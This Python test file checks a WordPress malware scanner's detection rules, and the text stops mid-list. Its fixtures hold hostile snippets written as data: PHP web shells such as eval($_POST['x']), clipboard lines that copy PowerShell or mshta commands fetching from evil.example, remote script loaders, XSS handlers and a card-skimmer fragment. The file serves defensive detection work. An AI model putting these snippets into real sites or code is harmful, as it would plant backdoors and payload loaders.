import json
import re
import time
import unittest

from ..intel.database_rules import load_database_rules, parse_database_rules
from . import matching
from .matching import compile_regex
from .scanner import DEFAULT_RULES_FILE

# A hidden iframe of another host carrying the attributes of a WordPress embed,
# its secret in a data-src that the browser does not load.
HIDDEN_COPIED_EMBED = (
        '<iframe class="wp-embedded-content" sandbox="allow-scripts" '
        'security="restricted" data-src="https://a.example/#?secret=abc" '
        'src="https://evil.example/" data-secret="abc" '
        'style="display:none"></iframe>'
    )

# A WordPress embed as WordPress hides it until its page has loaded.
HIDDEN_EMBED = (
        '<iframe class="wp-embedded-content" sandbox="allow-scripts" '
        'security="restricted" style="position: absolute; visibility: '
        'hidden;" src="https://blog.other.example/a/embed/#?secret=abc" '
        'data-secret="abc"></iframe>'
    )

# The iframe WordPress prints for an embedded post, as
# wp_filter_oembed_result() stores it, with the host of the post's site.
WORDPRESS_EMBED = (
        '<iframe class="wp-embedded-content" sandbox="allow-scripts" '
        'security="restricted" style="position: absolute; '
        'clip: rect(1px, 1px, 1px, 1px);" '
        'src="https://{host}/post/embed/#?secret=abc" data-secret="abc" '
        'width="600" height="338"></iframe>'
    )


class TestDefaultRules(unittest.TestCase):

    @classmethod
    def setUpClass(cls):
        with open(DEFAULT_RULES_FILE) as file:
            cls.rules = json.load(file)

    def test_rules_load(self):
        """The default rules pass validation and have unique IDs."""
        rule_set = load_database_rules(DEFAULT_RULES_FILE)
        self.assertEqual(len(rule_set.rules), len(self.rules))

    def test_rules_name_no_table(self):
        """Each rule applies to every table, so none names a table."""
        for rule in self.rules:
            with self.subTest(rule=rule['id']):
                self.assertNotIn('tables', rule)

    def test_patterns_compile(self):
        """Python's re accepts every pattern, exception and option name."""
        for rule in self.rules:
            specs = rule.get('unless', []) + (
                    [rule['option_name']] if 'option_name' in rule else []
                )
            if rule['kind'] == 'regex':
                specs.append(rule)
            else:
                bytes.fromhex(rule['pattern'].replace('*', ''))
            for spec in specs:
                with self.subTest(rule=rule['id']):
                    compile_regex(spec, r'www\.example\.test')

    def test_ids_are_names_with_versions(self):
        """
        Every rule has a readable ID of lowercase words joined by hyphens,
        and a version of at least 1.
        """
        for rule in self.rules:
            with self.subTest(rule=rule['id']):
                self.assertRegex(rule['id'], r'^[a-z0-9]+(?:-[a-z0-9]+)+$')
                self.assertGreaterEqual(rule['version'], 1)

    def test_iframe_rules_leave_wordpress_embeds_alone(self):
        """
        Every rule looking for iframes excludes WordPress's own embeds, but
        the rule for iframes from untrusted hosts, which reports an embed of
        another host and trusts the site's own.
        """
        iframe_rules = [
                rule for rule in self.rules
                if rule['kind'] == 'regex'
                and re.search(r'<iframe\b', rule['pattern'])
                and rule['id'] != 'ishacked-untrusted-iframe'
            ]
        self.assertTrue(iframe_rules)
        for rule in iframe_rules:
            with self.subTest(rule=rule['id']):
                self.assertIn('wp-embedded-content', rule['pattern'])

    def test_embed_players_trusted(self):
        """
        The embed codes of Amazon Music, Apple Music, Kindle previews and
        Mixcloud are not reported as untrusted iframes; the same paths on
        another host are.
        """
        rule = next(rule for rule in self.rules
                    if rule['id'] == 'ishacked-untrusted-iframe')
        pattern = compile_regex(rule, r'www\.example\.test')
        sources = [
                'https://music.amazon.com/embed/B0DQLJ7VZY/?id=6lYA8lfiHL',
                'https://music.amazon.co.uk/embed/B001MTVGS8/',
                'https://embed.music.apple.com/pl/album/1785642581',
                'https://read.amazon.com/kp/card?asin=B000FC0PDA',
                'https://read.amazon.com.au/kp/card?asin=B000FC0PDA',
                'https://www.mixcloud.com/widget/iframe/?feed=x',
                'https://player-widget.mixcloud.com/widget/iframe?feed=x',
            ]
        for source in sources:
            with self.subTest(source=source):
                self.assertIsNone(pattern.search(f'<iframe src="{source}">'))
        for source in ('https://music.amazon.com.evil.example/embed/',
                       'https://www.mixcloud.com.evil.example/widget/',
                       'https://evilmixcloud.com/widget/iframe/'):
            with self.subTest(source=source):
                self.assertIsNotNone(
                        pattern.search(f'<iframe src="{source}">')
                    )

    def _pattern(self, identifier: str):
        """
        @param identifier A rule's ID.
        @return The rule's regular expression, for a site at www.example.test.
        """
        rule = next(rule for rule in self.rules if rule['id'] == identifier)
        return compile_regex(rule, r'www\.example\.test')

    def test_google_trusted_for_maps_only(self):
        """
        Google Maps and My Maps embeds are not reported; any other address on
        www.google.com or maps.google.com is, such as its redirect notice,
        also when reached through .. in a maps path.
        """
        pattern = self._pattern('ishacked-untrusted-iframe')
        for source in (
                    'https://www.google.com/maps/embed?pb=!1m18',
                    'https://www.google.com/maps/embed/v1/place?key=x&q=y',
                    'https://www.google.com/maps/d/u/0/embed?mid=1',
                    'https://maps.google.com/maps?q=x&amp;output=embed',
                    'https:\\/\\/www.google.com\\/maps\\/embed?pb=x',
                ):
            with self.subTest(source=source):
                self.assertIsNone(pattern.search(f'<iframe src="{source}">'))
        for source in (
                    'https://www.google.com/url?q=https://evil.example/',
                    'https://maps.google.com/url?q=https://evil.example/',
                    'https://www.google.com/',
                    'https://www.google.com/maps/embed/../../url?q=x',
                    'https://www.google.com/maps/embed/%2e%2e/%2E%2E/url?q=x',
                    'https://www.google.com/maps/d/..\\..\\url?q=x',
                    'https://www.google.com/maps/embed/.\n./.\n./url?q=x',
                    'https://www.google.com/maps/embedx',
                    'https://maps.google.com/maps/url?q=x',
                ):
            with self.subTest(source=source):
                self.assertIsNotNone(
                        pattern.search(f'<iframe src="{source}">')
                    )

    def test_trusted_host_ends_at_its_port(self):
        """
        A trusted host, the site's own included, may be followed by a port
        but not by a user name, which would load another host, nor by a
        line break, which browsers remove.
        """
        checks = [
                ('ishacked-untrusted-iframe',
                 '<iframe src="https://www.youtube.com:443/embed/x">', False),
                ('ishacked-untrusted-iframe',
                 '<iframe src="https://www.youtube.com:x@evil.example/">',
                 True),
                ('ishacked-untrusted-iframe',
                 '<iframe src="https://www.youtube.com\n.evil.example/">',
                 True),
                ('ishacked-untrusted-iframe',
                 '<iframe src="https://www.example.test:x@evil.example/">',
                 True),
                ('ishacked-untrusted-script',
                 '<script src="https://player.vimeo.com:x@evil.example/">',
                 True),
                ('pressfence-script-loader',
                 "s=document.createElement('script');"
                 "s.src='https://player.vimeo.com:x@evil.example/a.js'", True),
                ('pressfence-script-loader',
                 "s=document.createElement('script');"
                 "s.src='https://player.vimeo.com/api/player.js'", False),
                ('pressfence-redirect',
                 'location.href="https://www.example.test:x@evil.example/"',
                 True),
                ('pressfence-redirect',
                 'location.href="https://www.example.test:8080/page"', False),
            ]
        for identifier, text, reported in checks:
            with self.subTest(rule=identifier, text=text):
                found = self._pattern(identifier).search(text)
                self.assertEqual(found is not None, reported)

    def test_scripts_trusted_but_not_iframes(self):
        """
        The embed scripts of TikTok and Vimeo and Vimeo's iframes are
        trusted; an iframe from www.tiktok.com is not, because its sign-in
        form shows in another site's frame. Nothing from fast.wistia.net is
        trusted: a Wistia video's call to action can be HTML of any kind.
        """
        script = self._pattern('ishacked-untrusted-script')
        frame = self._pattern('ishacked-untrusted-iframe')
        for source in ('https://www.tiktok.com/embed.js',
                       'https://player.vimeo.com/api/player.js'):
            with self.subTest(source=source):
                self.assertIsNone(script.search(f'<script src="{source}">'))
        self.assertIsNone(frame.search(
                '<iframe src="https://player.vimeo.com/video/76979871">'
            ))
        for source in ('https://www.tiktok.com/embed/v2/6718335390845095173',
                       'https://fast.wistia.net/embed/iframe/e4a27b971d'):
            with self.subTest(source=source):
                self.assertIsNotNone(frame.search(f'<iframe src="{source}">'))

    def test_inline_script_read_as_a_browser_reads_it(self):
        """
        A script tag is reported when a browser runs code from it: src or
        type inside another attribute does not hide it, nor does code opening
        with <!--. A tag with a src attribute, or whose first type is
        application/ld+json, or with no code, is not reported.
        """
        inline = self._pattern('ishacked-inline-script')
        for tag in (
                    '<script>a()</script>',
                    '<script><!--\na()\n</script>',
                    '<script data-src="x">a()</script>',
                    '<script id="a src=b">a()</script>',
                    '<script data-type="application/ld+json">a()</script>',
                    '<script title="type=application/ld+json">a()</script>',
                    '<script type="text/javascript" '
                    'type="application/ld+json">a()</script>',
                    '<script id="a"data-x="1">a()</script>',
                    '<script/id=x>a()</script>',
                    '<script id=\\"a\\">a()</script>'
                ):
            with self.subTest(tag=tag):
                self.assertIsNotNone(inline.search(tag))
        for tag in (
                    '<script src="x.js">a()</script>',
                    '<script id="a"src="x">a()</script>',
                    '<script/src=x>a()</script>',
                    '<script src=\\"x.js\\">a()</script>',
                    '<script type="application/ld+json">{}</script>',
                    '<script type=\\"application\\/ld+json\\">{}</script>',
                    '<script type="application/ld+json" '
                    'type="text/javascript">{}</script>',
                    '<script>\n</script>',
                    '<script-x>a()</script-x>'
                ):
            with self.subTest(tag=tag):
                self.assertIsNone(inline.search(tag))

    def test_spellings_read_alike_are_reported(self):
        """
        Each rule reports the spellings a browser or PHP reads the same way
        as the one it was written for, and not the look-alikes that do
        nothing.
        """
        cases = {
                'guardian-gaze-inline-event-xss': (
                    ['<img src=x onerror=a()>', '<svg/onload="a()">',
                     '<details open ontoggle="a()">',
                     '<input autofocus onfocus="a()">',
                     '<b style="animation:k 1s" onanimationstart="a()">',
                     '<body onpageshow="a()">',
                     '<img src=x onerror="$(\'b\');a()">',
                     '<img src=x onerror="\'\',a()">',
                     '<img src="x"onerror="a()">',
                     '<img src=x onerror=\\"a()\\">',
                     '<link rel=preload onload="this.rel=\'stylesheet\';'
                     '\'\';a()">'],
                    ['<link rel="preload" onload="this.onload=null;'
                     'this.rel=\'stylesheet\'">',
                     '<link rel="stylesheet" media="print" '
                     'onload="this.media=\'all\'">',
                     '<a onclick="a()" href="/">',
                     '<form><input required oninvalid="a()">',
                     '<img title="onerror=a()" src=x>',
                     '<img data-onerror="a()" src=x>']
                ),
                'guardian-gaze-javascript-uri-xss': (
                    ['<a href=javascript:a()>',
                     '<a href="javascript:void(0) ;a()">',
                     '<a href="javascript:void(0)//%0aa()">',
                     '<a href=\'javascript:void(0);"";a()\'>',
                     '<a href=\'javascript:;"";a()\'>',
                     '<a href=\\"javascript:a()\\">'],
                    ['<a href=javascript:void(0)>',
                     '<a href="javascript:void(0)">',
                     '<a href="javascript:void(0); ">',
                     '<a href=\'javascript:;\'>',
                     '<a href=\\"javascript:void(0)\\">']
                ),
                'guardian-gaze-hidden-iframe': (
                    ['<iframe style="width:0;height:0">',
                     '<iframe style="width:0em">',
                     '<iframe style="max-height: 0">',
                     '<iframe style="width:.0px">',
                     '<iframe style="width:0e0px">',
                     '<iframe style="width:+0px">',
                     '<iframe style="width:-0px">',
                     '<iframe style="width:0.5px">',
                     '<iframe style="width:5e-1px">',
                     '<iframe style="width:1e0px">',
                     HIDDEN_COPIED_EMBED,
                     HIDDEN_EMBED.replace(
                         'class="wp-embedded-content" ', ''
                     ).replace(
                         '></iframe>',
                         ' class/**/="wp-embedded-content"></iframe>'
                     )],
                    ['<iframe style="min-width:0">',
                     '<iframe style="line-height:0">',
                     '<iframe style="width:0.5em">',
                     '<iframe style="width:1.5px">',
                     '<iframe style="width:5e0px">',
                     '<iframe style="width:2px">',
                     HIDDEN_EMBED]
                ),
                'deep-malware-cleaner-hidden-iframe': (
                    [HIDDEN_COPIED_EMBED], []
                ),
                'deep-malware-cleaner-obfuscated-script': (
                    ['<script><!--\neval(a)</script>',
                     '<script>String . fromCharCode(65)</script>'],
                    []
                ),
                'ishacked-obfuscated-script': (
                    ['String . fromCharCode(65)',
                     'document . write(atob(a))'],
                    []
                ),
                'kvnbbg-document-write': (['document . write(a)'], []),
                'pressfence-card-skimmer': (
                    ['<script>if(a<b){x=cc_number}</script>'],
                    ['<script>a()</script><p>cc_number</p>']
                ),
                'pressfence-meta-refresh': (
                    ['<meta content="0;url=https://other.example/" '
                     'http-equiv="refresh">',
                     '<meta http-equiv="refresh" '
                     'content="0;https://other.example/">',
                     '<meta http-equiv="refresh" '
                     'content="0, //other.example/">'],
                    ['<meta http-equiv="refresh" '
                     'content="0;url=https://www.example.test/">',
                     '<meta http-equiv="refresh" content="0;url=/page">',
                     '<meta name="description" '
                     'content="0;https://other.example/">']
                ),
                'pressfence-redirect': (
                    ['location=`https://other.example/`',
                     'location . replace("https://other.example/")'],
                    ['location=`https://www.example.test/`',
                     "location='/page'", "location='\\t/page'",
                     "location='https:'+host",
                     "location='https://\\twww.example.test/'"]
                ),
                'pressfence-remote-import': (
                    ['import(`https://other.example/m.js`)'],
                    ['import(`https://www.clarity.ms/m.js`)']
                ),
                'pressfence-script-loader': (
                    ['s=document.createElement("script");'
                     's . src=`https://other.example/x.js`'],
                    ['s=document.createElement("script");'
                     's.src=`https://www.clarity.ms/x.js`',
                     's=document.createElement("script");s.src="/x.js"',
                     's=document.createElement("script");s.src="\\t/x.js"',
                     's=document.createElement("script");s.src="x.js"',
                     's=document.createElement("script");'
                     's.src="https:\\\\\\\\www.clarity.ms/x.js"']
                ),
                'kvnbbg-eval-usage': (
                    ['eval/**/(a)'], ['eval // note (a)', 'eval(/**/)']
                ),
                'exploit-scanner-drop-table': (
                    ['$wpdb->query("DROP/**/TABLE x")'],
                    ['$wpdb->query("DROP/*!a*/TABLE x")']
                ),
                'pressfence-string-timer': (['setTimeout(`a();`)'], []),
                'pressfence-constructor-call': (
                    ['[][`constructor`][`constructor`]("a")'], []
                ),
                'pressfence-assembled-property-name': (
                    ['window[`ev`+`al`]'], []
                ),
                'pressfence-hex-escaped-script': (
                    ['[' + '`\\x61`,' * 12 + ']'], []
                ),
                'pressfence-clipboard-command': (
                    ['clipboard . writeText("powershell -c a")'], []
                ),
                'pressfence-search-engine-visitors-only': (
                    ['if(document . referrer.indexOf("google.")>0)'], []
                ),
                'pressfence-hidden-link': (
                    ['<a style="left:-999em" href="/">',
                     '<div style="text-indent:-200rem"><a href="/">',
                     '<div style="display:none"><a href="/">',
                     '<div style="visibility: hidden"><p><a href="/">'],
                    ['<a style="left:-100%" href="/">',
                     '<div style="display:block"><a href="/">']
                ),
                'pressfence-links-hidden-by-size': (
                    ['<div style="opacity:0.0"><a href="/">',
                     '<div style="opacity:.0"><a href="/">',
                     '<div style="height:0;overflow-y:hidden"><a href="/">',
                     '<div style="overflow:clip;max-height:0"><a href="/">',
                     '<div style="width:0;overflow:hidden"><a href="/">',
                     '<div style="overflow-x:clip;max-width:0"><a href="/">',
                     '<div style="opacity:+0"><a href="/">',
                     '<div style="font-size:-0"><a href="/">'],
                    ['<div style="opacity:0.5"><a href="/">',
                     '<div style="line-height:0;overflow:hidden">'
                     '<a href="/">',
                     '<div style="min-width:0;overflow:hidden"><a href="/">',
                     '<div style="width:0;overflow-y:hidden"><a href="/">',
                     '<div style="height:0;overflow-x:hidden"><a href="/">',
                     '<div style="height:0"><a href="/">']
                ),
                'kvnbbg-remote-code-loader': (
                    ["file_get_contents('https://evil.example/x')",
                     "file_get_contents("
                     "'https://api.wordpress.org.evil.example/x')",
                     "file_get_contents("
                     "'https://evil.example/x?api.wordpress.org')"],
                    ["file_get_contents("
                     "'https://api.wordpress.org/plugins/info/1.2/')",
                     "wp_remote_get('https://api.wordpress.org:443/x')",
                     "wp_remote_get('https://api.wordpress.org?a=1')"]
                ),
                'ishacked-untrusted-iframe': (
                    [WORDPRESS_EMBED.format(host='blog.other.example'),
                     WORDPRESS_EMBED.format(host='blog.other.example')
                     .replace('src=', 'data-src="https://www.example.test'
                              '/#?secret=abc" src='),
                     WORDPRESS_EMBED.format(host='blog.other.example')
                     .replace('data-secret=', 'src="https://www.example.test'
                              '/#?secret=abc" data-secret='),
                     WORDPRESS_EMBED.format(host='blog.other.example')
                     .replace('<iframe ', '<iframe title="src=\'https://'
                              'www.example.test/#?secret=abc\'" ')],
                    [WORDPRESS_EMBED.format(host='www.example.test'),
                     WORDPRESS_EMBED.format(host='www.example.test:8080'),
                     WORDPRESS_EMBED.format(host='www.example.test')
                     .replace('"', '\\"').replace('/', '\\/')]
                ),
                'pressfence-iframe-css-function': (
                    ['<iframe style="width:calc(100% - 100%)">',
                     '<iframe style="max-width: min(0px, 5px)">',
                     '<iframe style="height:-webkit-calc(0px)">',
                     '<iframe style="width:CLAMP(0px,1px,2px)">',
                     '<iframe style="--a:0px;width:var(--a)">',
                     '<iframe style="width:round(0.4px, 1px)">',
                     '<iframe style="width:mod(5px, 5px)">',
                     '<iframe style="width:rem(5px, 5px)">',
                     '<iframe style="width:abs(0px)">',
                     '<iframe style="width:hypot(0px)">'],
                    ['<iframe style="grid-template-columns:minmax(1px,2px)">',
                     '<div style="width:calc(0px)">',
                     '<iframe title="calc(0px)" style="width:5px">',
                     '<iframe style="width:sign(0px)">',
                     '<iframe style="--a:0px;width:5px">']
                ),
                'pressfence-request-input-call': (
                    ['if(isset($_REQUEST["cmd"])){system($_REQUEST["cmd"]);}',
                     '$c = $_GET["c"]; system($c);',
                     'exec($_POST["c"], $o);',
                     'file_put_contents(ABSPATH . "x.php", $_POST["code"]);',
                     '$f = $_GET["f"]; $f($_GET["a"]);',
                     'call_user_func($_GET["f"], $_GET["a"]);',
                     'include $_GET["inc"];',
                     'move_uploaded_file($_FILES["f"]["tmp_name"], "x");',
                     'shell_exec($_SERVER["HTTP_X_CMD"]);',
                     'eval(file_get_contents("php://input")); $a($b);',
                     'system /* c */ ($_COOKIE["c"]);'],
                    ['require_once ABSPATH . "x.php"; echo $_GET["a"];',
                     'echo esc_html($_GET["x"]);',
                     'Include the file and read about $_GET here.',
                     '$_SERVER["REMOTE_ADDR"]; system("ls");',
                     'jQuery(function($){ $("a").click(); }); $_GET']
                ),
                'pressfence-global-variable-call': (
                    ['$GLOBALS["a"]($GLOBALS["b"]);',
                     "$GLOBALS['x'][3]('y');",
                     'global $a, $b; $a($b);',
                     'global $x;\n$y = 1;\n$x( $y );',
                     'GLOBAL $f; $f(1);',
                     'global $a /* c */; $a ($b);',
                     'global $b, $a; $a($b);',
                     'global $a; $a /* c */ ($b);'],
                    ['global $wpdb; $wpdb->query("x");',
                     "$GLOBALS['wp_query']->get('x');",
                     'global $post; setup_postdata($post);',
                     '$clean = function ($x) {}; $clean(1);',
                     'global $a; $b($a);',
                     'global warming costs $5; $5(']
                ),
                'pressfence-spam-terms': (
                    ['Buy Levitra now', 'tramadol 50mg', 'slot gacor',
                     'Judi  Online', 'replica watches', 'replica handbags',
                     'Replica\nRolex', 'fake rolex', 'no credit check loan',
                     'porn video', 'xxx video', 'escort service',
                     '[url=https://a.example/]a[/url]',
                     'https://telegra.ph/a-01-01'],
                    ['porn videos', 'extramadol', 'replica of the watches',
                     '[urls]', 'telegra-ph']
                ),
                'pressfence-unicode-escaped-letters': (
                    ['\\u{68}\\u{69}\\u{74}\\u{6e}\\u{6f}\\u{77}'],
                    ['\\u{68}\\u{69}\\u{74}\\u{6e}\\u{6f}']
                ),
            }
        for identifier, (reported, ignored) in cases.items():
            pattern = self._pattern(identifier)
            for text in reported:
                with self.subTest(rule=identifier, text=text):
                    self.assertIsNotNone(pattern.search(text))
            for text in ignored:
                with self.subTest(rule=identifier, text=text):
                    self.assertIsNone(pattern.search(text))

    def test_other_ways_to_the_same_effect_are_reported(self):
        """
        Each rule reports the other calls and elements that do what it looks
        for, and not the look-alikes that do something else.
        """
        cases = {
                'kvnbbg-eval-usage': (
                    ["(0,eval)('a')", "(0, window.eval)('a')", "(eval)('a')",
                     'p.then(eval)', "setTimeout(eval, 0, 'a')",
                     'var f = eval;', "eval.call(null, 'a')",
                     "[eval][0]('a')"],
                    ['Avoid eval, it is slow.', 'the function (eval) is',
                     '[eval](https://developer.mozilla.org/)', 'x == eval;',
                     'x(medieval)', 'x(evaluate)']
                ),
                'kvnbbg-document-write': (
                    ["document.writeln('<b>')"], ["document.writer('<b>')"]
                ),
                'pressfence-new-function': (
                    ["Function('a')()", "window.Function('a')()"],
                    ["function('a')", "myFunction('a')", 'Function()']
                ),
                'pressfence-constructor-call': (
                    ["[].filter.constructor('a')()",
                     "(() => {}).constructor('a')()",
                     'x.constructor`a```'],
                    ['this.constructor()', 'the constructor (a class)',
                     'see `obj.constructor` here']
                ),
                'pressfence-websocket': (
                    ["new window.WebSocket('wss://a.example/')"],
                    ["new WebSocketServer('x')"]
                ),
                'pressfence-redirect': (
                    ["window.open('https://other.example/', '_self')",
                     "open('//other.example/','_top')",
                     "window.open(\"https://other.example/\", \"_parent\")",
                     "Object.assign(location, "
                     "{href: 'https://other.example/'})",
                     "Object.assign(window.location,{hash:'a',"
                     "href:'https://other.example/'})"],
                    ["window.open('https://other.example/', '_blank')",
                     "window.open('https://www.example.test/', '_self')",
                     "Object.assign(location, "
                     "{href: 'https://www.example.test/'})",
                     "Object.assign(opts, {href: 'https://other.example/'})"]
                ),
                'pressfence-script-loader': (
                    ["jQuery.getScript('https://other.example/x.js')",
                     "$.getScript(\"//other.example/x.js\")",
                     "Object.assign(document.createElement('script'),"
                     "{async:true,src:'https://other.example/x.js'})"],
                    ["jQuery.getScript('https://www.clarity.ms/x.js')",
                     "jQuery.getScript('/x.js')",
                     "Object.assign(document.createElement('script'),"
                     "{src:'https://www.clarity.ms/x.js'})"]
                ),
                'pressfence-untrusted-object': (
                    ['<embed src="https://evil.example/x.html">',
                     '<object data="https://evil.example/x.html" '
                     'type="text/html"></object>',
                     '<embed data-type="application/x-shockwave-flash" '
                     'src="https://evil.example/x">',
                     '<embed type="text/html" '
                     'type="application/x-shockwave-flash" '
                     'src="https://evil.example/x">'],
                    ['<embed src="http://v.wordpress.com/a" '
                     'type="application/x-shockwave-flash">',
                     '<embed type=application/x-shockwave-flash '
                     'src="https://evil.example/x">',
                     '<object data="https://www.example.test/a.pdf"></object>',
                     '<embed src="https://www.youtube.com/embed/x">']
                ),
                'pressfence-base-address': (
                    ['<base href="https://evil.example/">',
                     '<base target=_self href=//evil.example/>'],
                    ['<base href="https://www.example.test/">']
                ),
                'pressfence-request-input-call': (
                    ['$o = `$_GET[c]`;', 'echo `ls {$d}`; $_POST',
                     'return `ls $d`; $_POST',
                     "array_map('system', [$_GET['c']]);",
                     "usort($a, 'passthru'); $x = $_REQUEST['a'];"],
                    ['const s = `${name}`; // $_GET',
                     'Read `$_GET` with care.',
                     "array_map('trim', $_POST);"]
                ),
            }
        for identifier, (reported, ignored) in cases.items():
            pattern = self._pattern(identifier)
            for text in reported:
                with self.subTest(rule=identifier, text=text):
                    self.assertIsNotNone(pattern.search(text))
            for text in ignored:
                with self.subTest(rule=identifier, text=text):
                    self.assertIsNone(pattern.search(text))

    def test_forms_of_the_fourth_review_are_reported(self):
        """
        Each rule reports the spellings and calls that do what it looks for
        and that it used to miss, and not the look-alikes that do something
        else.
        """
        cases = {
                'scanforge-spam-online-casino': (
                    ['online  casino', 'online\ncasino', 'Online\tCasino',
                     'online\xa0casino'],
                    ['onlinecasino', 'online-casino']
                ),
                'guardian-gaze-seo-spam': (
                    ['payday  loan', 'casino\nonline', 'cheap\tpills'],
                    ['paydayloan', 'payday-loan']
                ),
                'guardian-gaze-inline-event-xss': (
                    ['<track default oncuechange="x()">',
                     '<div onscrollsnapchange="x()">',
                     '<body onpagereveal="x()">', '<body onpagehide="x()">',
                     '<body onunload="x()">', '<body onbeforeunload="x()">'],
                    ['<track oncuechangex="x()">', '<body onpageswap="x()">']
                ),
                'ishacked-untrusted-script': (
                    ['<svg><script href="https://evil.example/x.js"></script>',
                     '<script xlink:href="//evil.example/x.js"></script>'],
                    ['<script href="https://www.clarity.ms/x.js"></script>',
                     '<script></script><link href="//evil.example/x.css">']
                ),
                'pressfence-remote-import': (
                    ['import "https://evil.example/m.js";',
                     "import x from 'https://evil.example/m.js';",
                     'import {a, b as c} from "//evil.example/m.js";',
                     'import * as m from "https://evil.example/m.js";',
                     'export * from "https://evil.example/m.js";'],
                    ['import x from "/m.js";', 'import x from "./m.js";',
                     'import x from "https://www.clarity.ms/m.js";',
                     'important "https://evil.example/"']
                ),
                'pressfence-redirect': (
                    ["location.host='evil.example'",
                     'window.location.hostname = "evil.example"'],
                    ["location.host='www.example.test'",
                     "if (location.host == 'evil.example') {}",
                     'location.host = location.host']
                ),
                'pressfence-clipboard-command': (
                    ['const command = `powershell -w hidden -c iex(x)`; '
                     'fetch(u); navigator.clipboard.writeText(command)',
                     't.value = "mshta https://evil.example/x"; t.select(); '
                     'document.execCommand("copy")',
                     "document.execCommand('copy'); alert('Win+R, then "
                     "paste: cmd /c x')"],
                    ['navigator.clipboard.writeText(url)',
                     'document.execCommand("copy")',
                     'powershell -c x; document.execCommand("bold")']
                ),
                'pressfence-search-engine-visitors-only': (
                    ['var r = document.referrer; if (r.indexOf("google.") '
                     '> -1) {}',
                     'if (/google|bing/.test(document.referrer)) {}',
                     "if (document.referrer.indexOf('google') > -1) {}",
                     'if (/google\\.|bing\\./i.test(document.referrer)) {}'],
                    ['var r = document.referrer; track(r);',
                     'document.referrer; googletagmanager()']
                ),
                'pressfence-ndsw-injector': (
                    ['if(typeof ndsw==="undefined"){}', 'if(ndsw===void 0){}',
                     'if(ndsw==undefined){}',
                     "if(typeof(ndsw)=='undefined'){}"],
                    ['if(ndsw===undefinedx){}', 'if(ndswx===undefined){}']
                ),
                'guardian-gaze-php-backdoor': (
                    ["<?php @eval($_POST['x']);",
                     "<?php \\system($_GET['c']);"],
                    ['<?php echo 1;']
                ),
                'ishacked-php-or-encoded-code': (
                    ["eval(@base64_decode('eA=='));",
                     "eval(\\base64_decode('eA=='));"],
                    ["eval(get_option('x'));"]
                ),
                'guardian-gaze-compressed-payload': (
                    ['eval(@gzinflate($x));', 'eval(\\gzinflate($x));'],
                    ['eval(gzinflate());']
                ),
                'guardian-gaze-shell-command-user-input': (
                    ["shell_exec(@$_GET['c']);"], ["shell_exec('ls');"]
                ),
                'guardian-gaze-chr-payload': (
                    ['chr(0x73).chr(0x79).chr(0x73).chr(0x74).chr(0x65)',
                     'chr(0163).chr(0171).chr(0163).chr(0164).chr(0145)',
                     'chr(0b1110011).chr(0o171).chr(115).chr(116).chr(101)'],
                    ['chr(a).chr(b).chr(c).chr(d).chr(e)',
                     'chr(0x73).chr(0x79)']
                ),
                'guardian-gaze-hex-encoding': (
                    ['"\\163\\171\\163\\164\\145\\155"',
                     '"\\x73\\171\\x73\\164\\x65\\155"'],
                    ['"\\1\\2\\3\\4\\5\\6"', '"\\x73\\x79"']
                ),
                'exploit-scanner-uname': (
                    ['uname  -a', 'uname\t-a'], ['uname -r']
                ),
                'pressfence-hidden-iframe': (
                    ['<iframe hidden src="x"></iframe>',
                     '<iframe src="x" width="1" height="1"></iframe>',
                     '<iframe style="opacity:0" src="x"></iframe>',
                     '<iframe style="position:absolute;left:-9999px" src="x">',
                     '<iframe style="visibility:collapse" src="x">',
                     '<iframe style="transform:scale(0)" src="x">',
                     '<iframe style="transform:translateX(-5000px)" src="x">',
                     '<iframe style="clip-path:inset(50%)" src="x">',
                     '<iframe style="position:absolute;clip:rect(0,0,0,0)">',
                     '<div style="display:none"><iframe src="x">',
                     '<div hidden><p><iframe src="x">',
                     '<style>.q{display:none}</style><iframe class="a q">',
                     '<style>#q{visibility:hidden}</style><iframe id="q">',
                     '<iframe class="q"></iframe><style>.q{opacity:0}</style>',
                     '<style>.a, .q { display: none }</style><div class="q">'
                     '<iframe src="x">',
                     '<div id="q"><iframe src="x"></div>'
                     '<style>#q{display:none}</style>',
                     '<div class="q"><iframe src="x"></div>'
                     '<style>.q{display:none}</style>',
                     '<iframe id="q" src="x"></iframe>'
                     '<style>#q{visibility:hidden}</style>'],
                    [HIDDEN_EMBED.replace('visibility: hidden;',
                                          'clip: rect(1px, 1px, 1px, 1px);'),
                     '<iframe src="x" width="100" height="1000"></iframe>',
                     '<iframe style="opacity:0.5" src="x">',
                     '<iframe style="clip-path:inset(10%)" src="x">',
                     '<iframe style="transform:scale(1)" src="x">',
                     '<div style="left:-50px"><iframe src="x">',
                     '<div style="overflow: hidden"><iframe src="x">',
                     '<div style="display:none"></div><iframe src="x">',
                     '<style>.q{display:none}</style><iframe class="qq">',
                     '<style>.q{color:red}</style><iframe class="q">',
                     '<iframe data-hidden="1" title="hidden" src="x">']
                ),
                'pressfence-hidden-link': (
                    ['<a hidden href="x">', '<div hidden><a href="x">',
                     '<div style="transform:translateX(-9999px)"><a href="x">',
                     '<div style="transform:scale(0)"><a href="x">',
                     '<div style="position:absolute;clip:rect(0 0 0 0)">'
                     '<a href="x">',
                     '<a href="x" style="visibility:collapse">',
                     '<style>.q{display:none}</style><div class="q">'
                     '<a href="x">',
                     '<style>.q{font-size:0}</style><a class="q" href="x">',
                     '<style>#q{display:none}</style><a id="q" href="x">',
                     '<a class="q" href="x"></a><style>.q{opacity:0}</style>',
                     '<div class="q"><a href="x"></div>'
                     '<style>.q{display:none}</style>',
                     '<a id="q" href="x"></a><style>#q{display:none}</style>',
                     '<div id="q"><a href="x"></div>'
                     '<style>#q{display:none}</style>'],
                    ['<div class="hidden"><a href="x">',
                     '<p style="overflow:hidden"><a href="x">',
                     '<a data-hidden href="x">',
                     '<style>.q{font-size:12px}</style><a class="q" href="x">']
                ),
                'pressfence-links-hidden-by-size': (
                    ['<a href="x" style="opacity:0">',
                     '<a href="x" style="font-size:0px">'],
                    ['<a href="x" style="opacity:0.5">',
                     '<a href="x" style="font-size:10px">']
                ),
                'pressfence-request-input-call': (
                    ["system(${'_GET'}['c']);",
                     "system($GLOBALS['_POST']['c']);",
                     "system(filter_input(INPUT_GET, 'c'));",
                     "$h = getallheaders(); system($h['X']);",
                     "$h = apache_request_headers(); exec($h['X']);",
                     "system(urldecode($_SERVER['QUERY_STRING']));",
                     "include $_SERVER['PATH_INFO'];",
                     '$f = fopen("x.php", "w"); fwrite($f, $_POST["c"]);',
                     "copy($_FILES['f']['tmp_name'], 'x.php');"],
                    ["copy($from, $to); echo $_GET['x'];",
